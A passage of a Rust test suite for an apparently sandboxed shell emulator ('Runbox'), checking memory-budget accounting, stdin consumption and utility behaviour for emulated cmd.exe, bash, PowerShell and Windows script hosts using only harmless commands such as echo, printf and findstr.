        stdin: Vec::new(),
        current_directory: r"C:\".into(),
        causes: Vec::new(),
    });
    assert!(
        matches!(result, Err(emulator_core::HostError::MemoryLimit)),
        "{result:?}"
    );
}

#[test]
fn child_memory_limit_is_not_converted_to_process_failure() {
    for scheduled in [false, true] {
        let mut runbox = Runbox::new_linux(AnalysisLimits {
            max_accounted_memory_bytes: Some(5),
            ..AnalysisLimits::default()
        });
        runbox
            .host_mut()
            .add_virtual_file("/data.ps1", b"Write-Output ok")
            .unwrap();
        let intent = ProcessIntent {
            program: "pwsh".into(),
            args: vec!["-File".into(), "/data.ps1".into()],
            command_line: "pwsh -File /data.ps1".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: "/".into(),
            causes: Vec::new(),
        };
        if scheduled {
            runbox.process_intent(intent).unwrap();
            assert!(matches!(
                runbox.run_next_process_slice(),
                Err(RunboxError::Host(emulator_core::HostError::MemoryLimit))
            ));
        } else {
            assert!(matches!(
                runbox.process_request(intent),
                Err(emulator_core::HostError::MemoryLimit)
            ));
        }
    }
}

#[test]
fn powershell_pipeline_memory_limit_propagates_through_runbox() {
    let command = "Write-Output 'abcde' | cmd.exe /c echo test";
    for scheduled in [false, true] {
        let mut runbox = Runbox::new_linux(AnalysisLimits {
            max_accounted_memory_bytes: Some(command.len() + 5),
            ..AnalysisLimits::default()
        });
        let intent = ProcessIntent {
            program: "pwsh".into(),
            args: vec!["-Command".into(), command.into()],
            command_line: "powershell pipeline memory test".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: "/".into(),
            causes: Vec::new(),
        };
        if scheduled {
            runbox.process_intent(intent).unwrap();
            assert!(matches!(
                runbox.run_next_process_slice(),
                Err(RunboxError::Host(emulator_core::HostError::MemoryLimit))
            ));
        } else {
            let result = runbox.process_request(intent);
            assert!(
                matches!(result, Err(emulator_core::HostError::MemoryLimit)),
                "{result:?}"
            );
        }
    }
}

#[test]
fn powershell_inherited_stdin_memory_limit_propagates_through_runbox() {
    let command = "cmd.exe /c echo test";
    for scheduled in [false, true] {
        let mut runbox = Runbox::new_linux(AnalysisLimits {
            max_accounted_memory_bytes: Some(command.len() + 11),
            ..AnalysisLimits::default()
        });
        let intent = ProcessIntent {
            program: "pwsh".into(),
            args: vec!["-Command".into(), command.into()],
            command_line: "powershell inherited stdin memory test".into(),
            origin: "test".into(),
            depth: 0,
            stdin: b"abcdef".to_vec(),
            current_directory: "/".into(),
            causes: Vec::new(),
        };
        if scheduled {
            runbox.process_intent(intent).unwrap();
            assert!(matches!(
                runbox.run_next_process_slice(),
                Err(RunboxError::Host(emulator_core::HostError::MemoryLimit))
            ));
        } else {
            assert!(matches!(
                runbox.process_request(intent),
                Err(emulator_core::HostError::MemoryLimit)
            ));
        }
    }
}

#[test]
fn powershell_console_input_staging_respects_memory_budget() {
    let command = "Write-Output ([Console]::ReadLine())";
    for scheduled in [false, true] {
        let mut runbox = Runbox::new_linux(AnalysisLimits {
            max_accounted_memory_bytes: Some(command.len() + 5),
            ..AnalysisLimits::default()
        });
        let intent = ProcessIntent {
            program: "pwsh".into(),
            args: vec!["-Command".into(), command.into()],
            command_line: "powershell console input memory test".into(),
            origin: "test".into(),
            depth: 0,
            stdin: b"abcdef".to_vec(),
            current_directory: "/".into(),
            causes: Vec::new(),
        };
        if scheduled {
            runbox.process_intent(intent).unwrap();
            assert!(matches!(
                runbox.run_next_process_slice(),
                Err(RunboxError::Host(emulator_core::HostError::MemoryLimit))
            ));
        } else {
            assert!(matches!(
                runbox.process_request(intent),
                Err(emulator_core::HostError::MemoryLimit)
            ));
        }
    }
    let mut runbox = Runbox::new_linux(AnalysisLimits {
        max_accounted_memory_bytes: Some(command.len() + 6),
        ..AnalysisLimits::default()
    });
    let result = runbox
        .process_request(ProcessIntent {
            program: "pwsh".into(),
            args: vec!["-Command".into(), command.into()],
            command_line: "powershell console input boundary test".into(),
            origin: "test".into(),
            depth: 0,
            stdin: b"abcdef".to_vec(),
            current_directory: "/".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.stdout, b"abcdef\n");
    assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);
}

#[test]
fn cmd_command_and_stdin_share_memory_budget() {
    let command = "echo test";
    let input = b"input";
    for scheduled in [false, true] {
        for enough in [false, true] {
            let mut runbox = Runbox::new(AnalysisLimits {
                max_accounted_memory_bytes: Some(
                    command.len() + input.len() - usize::from(!enough),
                ),
                ..AnalysisLimits::default()
            });
            let intent = ProcessIntent {
                program: "cmd.exe".into(),
                args: vec!["/c".into(), "echo".into(), "test".into()],
                command_line: "cmd command memory test".into(),
                origin: "test".into(),
                depth: 0,
                stdin: input.to_vec(),
                current_directory: r"C:\".into(),
                causes: Vec::new(),
            };
            let result = if scheduled {
                runbox.process_intent(intent).unwrap();
                runbox
                    .run_next_process_slice()
                    .map(|slice| slice.unwrap().result.unwrap())
                    .map_err(|error| {
                        matches!(
                            error,
                            RunboxError::Host(emulator_core::HostError::MemoryLimit)
                        )
                    })
            } else {
                runbox
                    .process_request(intent)
                    .map(|result| result.unwrap())
                    .map_err(|error| matches!(error, emulator_core::HostError::MemoryLimit))
            };
            if enough {
                assert_eq!(result.unwrap().stdout, b"test\r\n");
            } else {
                assert!(matches!(result, Err(true)));
            }
            assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);
        }
    }
}

#[test]
fn cmd_console_input_staging_respects_memory_budget() {
    let command = "echo test";
    for scheduled in [false, true] {
        let mut runbox = Runbox::new(AnalysisLimits {
            max_accounted_memory_bytes: Some(command.len() + 5),
            ..AnalysisLimits::default()
        });
        let intent = ProcessIntent {
            program: "cmd.exe".into(),
            args: vec!["/c".into(), command.into()],
            command_line: "cmd console input memory test".into(),
            origin: "test".into(),
            depth: 0,
            stdin: b"abcdef".to_vec(),
            current_directory: r"C:\".into(),
            causes: Vec::new(),
        };
        if scheduled {
            runbox.process_intent(intent).unwrap();
            assert!(matches!(
                runbox.run_next_process_slice(),
                Err(RunboxError::Host(emulator_core::HostError::MemoryLimit))
            ));
        } else {
            assert!(matches!(
                runbox.process_request(intent),
                Err(emulator_core::HostError::MemoryLimit)
            ));
        }
    }
    let mut runbox = Runbox::new(AnalysisLimits {
        max_accounted_memory_bytes: Some(command.len() + 6),
        ..AnalysisLimits::default()
    });
    let result = runbox
        .process_request(ProcessIntent {
            program: "cmd.exe".into(),
            args: vec!["/c".into(), command.into()],
            command_line: "cmd console input boundary test".into(),
            origin: "test".into(),
            depth: 0,
            stdin: b"abcdef".to_vec(),
            current_directory: r"C:\".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.stdout, b"test\r\n");
    assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);
}

#[test]
fn cmd_child_input_staging_shares_parent_memory_budget() {
    let command = "findstr abc";
    for scheduled in [false, true] {
        let mut runbox = Runbox::new(AnalysisLimits {
            max_accounted_memory_bytes: Some(command.len() + 11),
            ..AnalysisLimits::default()
        });
        let intent = ProcessIntent {
            program: "cmd.exe".into(),
            args: vec!["/c".into(), command.into()],
            command_line: "cmd child input memory test".into(),
            origin: "test".into(),
            depth: 0,
            stdin: b"abcdef".to_vec(),
            current_directory: r"C:\".into(),
            causes: Vec::new(),
        };
        if scheduled {
            runbox.process_intent(intent).unwrap();
            assert!(matches!(
                runbox.run_next_process_slice(),
                Err(RunboxError::Host(emulator_core::HostError::MemoryLimit))
            ));
        } else {
            assert!(matches!(
                runbox.process_request(intent),
                Err(emulator_core::HostError::MemoryLimit)
            ));
        }
        assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);
    }
}

#[test]
fn associated_batch_input_staging_respects_memory_budget() {
    for scheduled in [false, true] {
        let mut runbox = Runbox::new(AnalysisLimits {
            max_accounted_memory_bytes: Some(18),
            ..AnalysisLimits::default()
        });
        runbox
            .host_mut()
            .add_virtual_file(r"C:\test.bat", b"echo test")
            .unwrap();
        let intent = ProcessIntent {
            program: r"C:\test.bat".into(),
            args: Vec::new(),
            command_line: "batch input memory test".into(),
            origin: "test".into(),
            depth: 0,
            stdin: b"0123456789".to_vec(),
            current_directory: r"C:\".into(),
            causes: Vec::new(),
        };
        if scheduled {
            runbox.process_intent(intent).unwrap();
            assert!(matches!(
                runbox.run_next_process_slice(),
                Err(RunboxError::Host(emulator_core::HostError::MemoryLimit))
            ));
        } else {
            assert!(matches!(
                runbox.process_request(intent),
                Err(emulator_core::HostError::MemoryLimit)
            ));
        }
    }
    let mut runbox = Runbox::new(AnalysisLimits {
        max_accounted_memory_bytes: Some(19),
        ..AnalysisLimits::default()
    });
    runbox
        .host_mut()
        .add_virtual_file(r"C:\test.bat", b"echo test")
        .unwrap();
    let result = runbox
        .process_request(ProcessIntent {
            program: r"C:\test.bat".into(),
            args: Vec::new(),
            command_line: "batch input boundary test".into(),
            origin: "test".into(),
            depth: 0,
            stdin: b"0123456789".to_vec(),
            current_directory: r"C:\".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.stdout, b"test\r\n");
    assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);
}

#[test]
fn bash_input_staging_respects_memory_budget() {
    let single = "echo first";
    let multiple = "echo first; echo second";
    for scheduled in [false, true] {
        let mut runbox = Runbox::new_linux(AnalysisLimits {
            max_accounted_memory_bytes: Some(multiple.len() + 5),
            ..AnalysisLimits::default()
        });
        let intent = ProcessIntent {
            program: "bash".into(),
            args: vec!["-c".into(), multiple.into()],
            command_line: "bash input memory test".into(),
            origin: "test".into(),
            depth: 0,
            stdin: b"abcdef".to_vec(),
            current_directory: "/".into(),
            causes: Vec::new(),
        };
        if scheduled {
            runbox.process_intent(intent).unwrap();
            assert!(matches!(
                runbox.run_next_process_slice(),
                Err(RunboxError::Host(emulator_core::HostError::MemoryLimit))
            ));
        } else {
            assert!(matches!(
                runbox.process_request(intent),
                Err(emulator_core::HostError::MemoryLimit)
            ));
        }
    }

    let mut runbox = Runbox::new_linux(AnalysisLimits {
        max_accounted_memory_bytes: Some(single.len() + 6),
        ..AnalysisLimits::default()
    });
    let mut intent = scheduled_bash(single);
    intent.stdin = b"abcdef".to_vec();
    let result = runbox.process_request(intent).unwrap().unwrap();
    assert_eq!(result.stdout, b"first\n");
    assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);

    let mut runbox = Runbox::new_linux(AnalysisLimits {
        max_accounted_memory_bytes: Some(multiple.len() + 6),
        ..AnalysisLimits::default()
    });
    let mut intent = scheduled_bash(multiple);
    intent.stdin = b"abcdef".to_vec();
    runbox.process_intent(intent).unwrap();
    let slice = runbox.run_next_process_slice().unwrap().unwrap();
    assert!(slice.result.is_none());
    assert_eq!(
        runbox.host().memory_budget().unwrap().used(),
        multiple.len() + 6
    );
    let mut second = scheduled_bash("echo other");
    second.stdin = b"abcdef".to_vec();
    runbox.process_intent(second).unwrap();
    assert!(matches!(
        runbox.run_next_process_slice(),
        Err(RunboxError::Host(emulator_core::HostError::MemoryLimit))
    ));
    assert_eq!(
        runbox.host().memory_budget().unwrap().used(),
        multiple.len() + 6
    );
    assert!(runbox.interrupt_suspended_process(slice.id).unwrap());
    assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);

    let mut runbox = Runbox::new_linux(AnalysisLimits {
        max_accounted_memory_bytes: Some(multiple.len() + 6),
        ..AnalysisLimits::default()
    });
    let mut intent = scheduled_bash(multiple);
    intent.stdin = b"abcdef".to_vec();
    runbox.process_intent(intent).unwrap();
    let first = runbox.run_next_process_slice().unwrap().unwrap();
    assert!(first.result.is_none());
    assert_eq!(
        runbox.host().memory_budget().unwrap().used(),
        multiple.len() + 6
    );
    let second = runbox.run_next_process_slice().unwrap().unwrap();
    assert_eq!(second.result.unwrap().stdout, b"first\nsecond\n");
    assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);
}

#[test]
fn bash_script_from_stdin_respects_memory_budget() {
    let input = b"echo first; echo second\n";
    for scheduled in [false, true] {
        let mut runbox = Runbox::new_linux(AnalysisLimits {
            max_accounted_memory_bytes: Some(input.len() - 1),
            ..AnalysisLimits::default()
        });
        let mut intent = scheduled_bash("");
        intent.args.clear();
        intent.stdin = input.to_vec();
        if scheduled {
            runbox.process_intent(intent).unwrap();
            assert!(matches!(
                runbox.run_next_process_slice(),
                Err(RunboxError::Host(emulator_core::HostError::MemoryLimit))
            ));
        } else {
            assert!(matches!(
                runbox.process_request(intent),
                Err(emulator_core::HostError::MemoryLimit)
            ));
        }
        assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);
    }

    let mut runbox = Runbox::new_linux(AnalysisLimits {
        max_accounted_memory_bytes: Some(input.len()),
        ..AnalysisLimits::default()
    });
    let mut intent = scheduled_bash("");
    intent.args.clear();
    intent.stdin = input.to_vec();
    runbox.process_intent(intent).unwrap();
    let first = runbox.run_next_process_slice().unwrap().unwrap();
    assert!(first.result.is_none());
    assert_eq!(runbox.host().memory_budget().unwrap().used(), input.len());
    let second = runbox.run_next_process_slice().unwrap().unwrap();
    let result = second.result.unwrap();
    assert_eq!(result.stdout, b"first\nsecond\n");
    assert_eq!(result.stdin_consumed, Some(input.len()));
    assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);

    let mut runbox = Runbox::new_linux(AnalysisLimits {
        max_accounted_memory_bytes: Some(4),
        ..AnalysisLimits::default()
    });
    let mut intent = scheduled_bash("");
    intent.args.clear();
    intent.stdin = b"#\xff\n".to_vec();
    assert!(matches!(
        runbox.process_request(intent),
        Err(emulator_core::HostError::MemoryLimit)
    ));

    let mut runbox = Runbox::new_linux(AnalysisLimits {
        max_accounted_memory_bytes: Some(5),
        ..AnalysisLimits::default()
    });
    let mut intent = scheduled_bash("");
    intent.args.clear();
    intent.stdin = b"#\xff\n".to_vec();
    let result = runbox.process_request(intent).unwrap().unwrap();
    assert_eq!(result.stdin_consumed, Some(3));
    assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);

    let mut runbox = Runbox::new_linux(AnalysisLimits {
        max_accounted_memory_bytes: Some(input.len()),
        ..AnalysisLimits::default()
    });
    let mut intent = scheduled_bash("");
    intent.args.clear();
    intent.stdin = input.to_vec();
    runbox.process_intent(intent).unwrap();
    let first = runbox.run_next_process_slice().unwrap().unwrap();
    assert!(first.result.is_none());
    assert_eq!(runbox.host().memory_budget().unwrap().used(), input.len());
    assert!(runbox.interrupt_suspended_process(first.id).unwrap());
    assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);
}

#[test]
fn bash_pipeline_memory_limit_propagates_through_dispatch() {
    let script = "printf hello | wc -c";
    for scheduled in [false, true] {
        for spare in [4, 5] {
            let mut runbox = Runbox::new_linux(AnalysisLimits {
                max_accounted_memory_bytes: Some(script.len() + spare),
                ..AnalysisLimits::default()
            });
            let intent = scheduled_bash(script);
            let result = if scheduled {
                runbox.process_intent(intent).unwrap();
                loop {
                    match runbox.run_next_process_slice() {
                        Ok(Some(slice)) => {
                            if let Some(result) = slice.result {
                                break Ok(result);
                            }
                        }
                        Ok(None) => panic!("pipeline stopped without a result"),
                        Err(error) => {
                            break Err(matches!(
                                error,
                                RunboxError::Host(emulator_core::HostError::MemoryLimit)
                            ));
                        }
                    }
                }
            } else {
                runbox
                    .process_request(intent)
                    .map(|result| result.unwrap())
                    .map_err(|error| matches!(error, emulator_core::HostError::MemoryLimit))
            };
            if spare == 4 {
                assert!(result.unwrap_err());
            } else {
                assert_eq!(result.unwrap().stdout, b"5\n");
            }
            assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);
        }
    }
}

#[test]
fn bash_process_substitution_read_limit_propagates_through_dispatch() {
    let script = "echo abc > >(cat > /tmp/output)";
    for scheduled in [false, true] {
        for spare in [3, 4] {
            let mut runbox = Runbox::new_linux(AnalysisLimits {
                max_accounted_memory_bytes: Some(script.len() + spare),
                ..AnalysisLimits::default()
            });
            let intent = scheduled_bash(script);
            let result = if scheduled {
                runbox.process_intent(intent).unwrap();
                runbox
                    .run_next_process_slice()
                    .map(|slice| slice.unwrap().result.unwrap())
                    .map_err(|error| {
                        matches!(
                            error,
                            RunboxError::Host(emulator_core::HostError::MemoryLimit)
                        )
                    })
            } else {
                runbox
                    .process_request(intent)
                    .map(|result| result.unwrap())
                    .map_err(|error| matches!(error, emulator_core::HostError::MemoryLimit))
            };
            if spare == 3 {
                assert!(result.unwrap_err());
                assert!(runbox.host().virtual_file("/tmp/output").is_none());
            } else {
                assert_eq!(result.unwrap().exit_code, 0);
                assert_eq!(
                    runbox.host().virtual_file("/tmp/output"),
                    Some(b"abc\n".as_slice())
                );
            }
            assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);
        }
    }
}

#[test]
fn bash_command_and_stdin_share_memory_budget() {
    let script = "echo first; echo second";
    let input = b"input";
    for scheduled in [false, true] {
        for enough in [false, true] {
            let mut runbox = Runbox::new_linux(AnalysisLimits {
                max_accounted_memory_bytes: Some(script.len() + input.len() - usize::from(!enough)),
                ..AnalysisLimits::default()
            });
            let mut intent = scheduled_bash(script);
            intent.stdin = input.to_vec();
            if scheduled {
                runbox.process_intent(intent).unwrap();
                let result = runbox.run_next_process_slice();
                if enough {
                    let first = result.unwrap().unwrap();
                    assert!(first.result.is_none());
                    assert_eq!(
                        runbox.host().memory_budget().unwrap().used(),
                        script.len() + input.len()
                    );
                    assert_eq!(
                        runbox
                            .run_next_process_slice()
                            .unwrap()
                            .unwrap()
                            .result
                            .unwrap()
                            .stdout,
                        b"first\nsecond\n"
                    );
                } else {
                    assert!(matches!(
                        result,
                        Err(RunboxError::Host(emulator_core::HostError::MemoryLimit))
                    ));
                }
            } else {
                let result = runbox.process_request(intent);
                if enough {
                    assert_eq!(result.unwrap().unwrap().stdout, b"first\nsecond\n");
                } else {
                    assert!(matches!(result, Err(emulator_core::HostError::MemoryLimit)));
                }
            }
            assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);
        }
    }
}

#[test]
fn bash_script_file_and_stdin_share_memory_budget() {
    let script = b"echo first; echo second\n";
    let input = b"input";
    for scheduled in [false, true] {
        let mut runbox = Runbox::new_linux(AnalysisLimits {
            max_accounted_memory_bytes: Some(script.len() + input.len() - 1),
            ..AnalysisLimits::default()
        });
        runbox
            .host_mut()
            .add_virtual_file("/test.sh", script)
            .unwrap();
        let mut intent = scheduled_bash("");
        intent.args = vec!["/test.sh".into()];
        intent.stdin = input.to_vec();
        if scheduled {
            runbox.process_intent(intent).unwrap();
            assert!(matches!(
                runbox.run_next_process_slice(),
                Err(RunboxError::Host(emulator_core::HostError::MemoryLimit))
            ));
        } else {
            assert!(matches!(
                runbox.process_request(intent),
                Err(emulator_core::HostError::MemoryLimit)
            ));
        }
        assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);
    }

    let mut runbox = Runbox::new_linux(AnalysisLimits {
        max_accounted_memory_bytes: Some(script.len() + input.len()),
        ..AnalysisLimits::default()
    });
    runbox
        .host_mut()
        .add_virtual_file("/test.sh", script)
        .unwrap();
    let mut intent = scheduled_bash("");
    intent.args = vec!["/test.sh".into()];
    intent.stdin = input.to_vec();
    runbox.process_intent(intent).unwrap();
    let first = runbox.run_next_process_slice().unwrap().unwrap();
    assert!(first.result.is_none());
    assert_eq!(
        runbox.host().memory_budget().unwrap().used(),
        script.len() + input.len()
    );
    let second = runbox.run_next_process_slice().unwrap().unwrap();
    assert_eq!(second.result.unwrap().stdout, b"first\nsecond\n");
    assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);
}

#[test]
fn associated_script_text_shares_the_input_memory_budget() {
    for (path, script, expected) in [
        ("/test.sh", b"echo ok\n".as_slice(), b"ok\n".as_slice()),
        (
            "/test.ps1",
            b"Write-Output ok\n".as_slice(),
            b"ok\n".as_slice(),
        ),
        ("/test.bat", b"echo ok\n".as_slice(), b"ok\r\n".as_slice()),
    ] {
        let input = b"input";
        for scheduled in [false, true] {
            for enough in [false, true] {
                let mut runbox = Runbox::new_linux(AnalysisLimits {
                    max_accounted_memory_bytes: Some(
                        script.len() + input.len() - usize::from(!enough),
                    ),
                    ..AnalysisLimits::default()
                });
                runbox.host_mut().add_virtual_file(path, script).unwrap();
                runbox
                    .host_mut()
                    .set_virtual_file_mode(path, 0o755)
                    .unwrap();
                let intent = ProcessIntent {
                    program: path.into(),
                    args: Vec::new(),
                    command_line: "associated script memory test".into(),
                    origin: "test".into(),
                    depth: 0,
                    stdin: input.to_vec(),
                    current_directory: "/".into(),
                    causes: Vec::new(),
                };
                let result = if scheduled {
                    runbox.process_intent(intent).unwrap();
                    runbox
                        .run_next_process_slice()
                        .map(|slice| slice.unwrap().result.unwrap())
                        .map_err(|error| {
                            matches!(
                                error,
                                RunboxError::Host(emulator_core::HostError::MemoryLimit)
                            )
                        })
                } else {
                    runbox
                        .process_request(intent)
                        .map(|result| result.unwrap())
                        .map_err(|error| matches!(error, emulator_core::HostError::MemoryLimit))
                };
                if enough {
                    assert_eq!(result.unwrap().stdout, expected, "{path}");
                } else {
                    assert!(matches!(result, Err(true)), "{path}");
                }
                assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);
            }
        }
    }
}

#[test]
fn bash_read_preserves_carriage_returns_through_runbox() {
    for scheduled in [false, true] {
        let mut runbox = Runbox::new_linux(AnalysisLimits::default());
        let mut intent = scheduled_bash(r#"read -r line; printf '<%s>' "$line""#);
        intent.stdin = b"value\r\n".to_vec();
        let result = if scheduled {
            runbox.process_intent(intent).unwrap();
            loop {
                if let Some(result) = runbox.run_next_process_slice().unwrap().unwrap().result {
                    break result;
                }
            }
        } else {
            runbox.process_request(intent).unwrap().unwrap()
        };
        assert_eq!(result.stdout, b"<value\r>");
        assert_eq!(result.stdin_consumed, Some(7));
    }
}

#[test]
fn bash_read_uses_custom_ifs_through_runbox() {
    for scheduled in [false, true] {
        let mut runbox = Runbox::new_linux(AnalysisLimits::default());
        let mut intent =
            scheduled_bash(r#"IFS=,; read -r a b c; printf '<%s>|<%s>|<%s>' "$a" "$b" "$c""#);
        intent.stdin = b",a,,b,\n".to_vec();
        let result = if scheduled {
            runbox.process_intent(intent).unwrap();
            loop {
                if let Some(result) = runbox.run_next_process_slice().unwrap().unwrap().result {
                    break result;
                }
            }
        } else {
            runbox.process_request(intent).unwrap().unwrap()
        };
        assert_eq!(result.stdout, b"<>|<a>|<,b,>");
        assert_eq!(result.stdin_consumed, Some(7));
    }
}

#[test]
fn powershell_can_pipe_to_argumentless_native_utility() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    let result = runbox
        .process_request(ProcessIntent {
            program: "pwsh".into(),
            args: vec!["-Command".into(), "Write-Output 'pipe' | more.com".into()],
            command_line: "powershell native utility test".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: "/".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.stdout, b"pipe\n");
    assert_eq!(result.exit_code, 0);
}

#[test]
fn windows_text_utilities_report_access_denied() {
    for (program, args) in [
        ("find.exe", vec!["needle", "data.txt"]),
        ("findstr.exe", vec!["needle", "data.txt"]),
        ("more.com", vec!["data.txt"]),
        ("sort.exe", vec!["data.txt"]),
    ] {
        let intent = ProcessIntent {
            program: program.into(),
            args: args.iter().map(|arg| (*arg).into()).collect(),
            command_line: program.into(),
            origin: "test".into(),
            depth: 0,
            stdin: b"retained\n".to_vec(),
            current_directory: "/".into(),
            causes: Vec::new(),
        };
        let mut denied = Runbox::new_linux(AnalysisLimits::default());
        denied
            .host_mut()
            .add_virtual_file("/data.txt", b"needle")
            .unwrap();
        denied
            .host_mut()
            .set_virtual_file_mode("/data.txt", 0o200)
            .unwrap();
        let result = denied.process_request(intent).unwrap().unwrap();
        assert_ne!(result.exit_code, 0, "{program}");
        assert!(!result.stderr.is_empty(), "{program}");
        assert_eq!(result.stdin_consumed, Some(0), "{program}");
    }
}

#[test]
fn windows_text_utilities_accept_absolute_posix_file_operands() {
    for platform in [HostPlatform::Linux, HostPlatform::MacOs] {
        for (program, args, expected) in [
            (
                "find.exe",
                vec!["/i", "needle", "/data.txt"],
                b"Needle file\n".as_slice(),
            ),
            (
                "findstr.exe",
                vec!["/i", "needle", "/data.txt"],
                b"Needle file\n".as_slice(),
            ),
            ("more.com", vec!["/data.txt"], b"Needle file\n".as_slice()),
            (
                "sort.exe",
                vec!["/r", "/data.txt"],
                b"Needle file\n".as_slice(),
            ),
            ("find.exe", vec!["needle", "/missing.txt"], b"".as_slice()),
        ] {
            for scheduled in [false, true] {
                let mut runbox = match platform {
                    HostPlatform::Linux => Runbox::new_linux(AnalysisLimits::default()),
                    HostPlatform::MacOs => Runbox::new_macos(AnalysisLimits::default()),
                    HostPlatform::Windows => unreachable!(),
                };
                runbox
                    .host_mut()
                    .add_virtual_file("/data.txt", b"Needle file\n")
                    .unwrap();
                let intent = ProcessIntent {
                    program: program.into(),
                    args: args.iter().map(|arg| (*arg).into()).collect(),
                    command_line: program.into(),
                    origin: "test".into(),
                    depth: 0,
                    stdin: b"needle stdin\n".to_vec(),
                    current_directory: "/".into(),
                    causes: Vec::new(),
                };
                let result = if scheduled {
                    runbox.process_intent(intent).unwrap();
                    runbox
                        .run_next_process_slice()
                        .unwrap()
                        .unwrap()
                        .result
                        .unwrap()
                } else {
                    runbox.process_request(intent).unwrap().unwrap()
                };
                assert_eq!(
                    result.stdin_consumed,
                    Some(0),
                    "{platform:?}: {program} {args:?}"
                );
                assert_eq!(result.stdout, expected, "{platform:?}: {program} {args:?}");
            }
        }
    }
}

#[test]
fn associated_script_launches_report_unread_stdin() {
    let mut runbox = Runbox::new(AnalysisLimits::default());
    runbox
        .host_mut()
        .add_virtual_file(r"C:\Temp\script.vbs", b"WScript.Echo \"ok\"")
        .unwrap();
    for path in [
        r"C:\Temp\missing.ps1",
        r"C:\Temp\missing.sh",
        r"C:\Temp\missing.js",
        r"C:\Temp\script.vbs",
    ] {
        let result = runbox
            .process_request(ProcessIntent {
                program: path.into(),
                args: Vec::new(),
                command_line: path.into(),
                origin: "test".into(),
                depth: 0,
                stdin: b"retained".to_vec(),
                current_directory: r"C:\Temp".into(),
                causes: Vec::new(),
            })
            .unwrap()
            .unwrap();
        assert_eq!(result.stdin_consumed, Some(0), "{path}");
    }

    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    let result = runbox
        .process_request(ProcessIntent {
            program: "bash".into(),
            args: vec!["-c".into(), "./missing.sh; cat".into()],
            command_line: "bash -c missing-script-test".into(),
            origin: "test".into(),
            depth: 0,
            stdin: b"retained\n".to_vec(),
            current_directory: "/".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.stdout, b"retained\n");
}

#[test]
fn windows_script_hosts_report_unread_stdin() {
    let mut runbox = Runbox::new(AnalysisLimits::default());
    runbox
        .host_mut()
        .add_virtual_file(r"C:\Temp\script.vbs", b"WScript.Echo \"ok\"")
        .unwrap();
    for (program, args) in [
        ("cscript.exe", vec!["script.vbs"]),
        ("wscript.exe", vec!["missing.vbs"]),
        ("cscript.exe", vec![]),
        ("mshta.exe", vec!["javascript:1"]),
        ("mshta.exe", vec!["missing.hta"]),
    ] {
        let result = runbox
            .process_request(ProcessIntent {
                program: program.into(),
                args: args.iter().map(|arg| (*arg).into()).collect(),
                command_line: program.into(),
                origin: "test".into(),
                depth: 0,
                stdin: b"retained".to_vec(),
                current_directory: r"C:\Temp".into(),
                causes: Vec::new(),
            })
            .unwrap()
            .unwrap();
        assert_eq!(result.stdin_consumed, Some(0), "{program}: {args:?}");
    }

    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    let result = runbox
        .process_request(ProcessIntent {
            program: "bash".into(),
            args: vec!["-c".into(), "cscript.exe missing.vbs; cat".into()],
            command_line: "bash -c wscript-stdin-test".into(),
            origin: "test".into(),
            depth: 0,
            stdin: b"retained\n".to_vec(),
            current_directory: "/".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.stdout, b"retained\n");
}

struct ReadOne;
impl crate::CommandHandler for ReadOne {
    fn execute(
        &self,
        intent: &ProcessIntent,
        host: &mut dyn Host,
    ) -> Result<ProcessResult, emulator_core::HostError> {
        host.write_file("/seen", &intent.stdin, true, Engine::Runbox, intent.depth)?;
        host.write_file("/seen", b"|", true, Engine::Runbox, intent.depth)?;
        Ok(ProcessResult {
            stdin_consumed: Some(intent.stdin.len().min(1)),
            ..ProcessResult::default()
        })
    }
}

#[test]
fn cmd_inherits_stdin_for_external_children() {
    for (script, expected_seen, expected_consumed) in [
        ("readone & readone", b"a\xffz|\xffz|".as_slice(), 2),
        (
            "echo piped | readone & readone",
            b"piped\r\n|a\xffz|".as_slice(),
            1,
        ),
        (
            "echo abc | (readone & readone)",
            b"abc\r\n|bc\r\n|".as_slice(),
            0,
        ),
    ] {
        for scheduled in [false, true] {
            let mut runbox = Runbox::new_linux(AnalysisLimits::default());
            runbox.register_command("readone", ReadOne);
            let intent = ProcessIntent {
                program: "cmd.exe".into(),
                args: vec!["/c".into(), script.into()],
                command_line: "cmd stdin test".into(),
                origin: "test".into(),
                depth: 0,
                stdin: b"a\xffz".to_vec(),
                current_directory: "/".into(),
                causes: Vec::new(),
            };
            let result = if scheduled {
                runbox.process_intent(intent).unwrap();
                runbox
                    .run_next_process_slice()
                    .unwrap()
                    .unwrap()
                    .result
                    .unwrap()
            } else {
                runbox.process_request(intent).unwrap().unwrap()
            };
            assert_eq!(result.stdin_consumed, Some(expected_consumed), "{script}");
            assert_eq!(runbox.host().virtual_file("/seen"), Some(expected_seen));
        }
    }

    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox.register_command("readone", ReadOne);
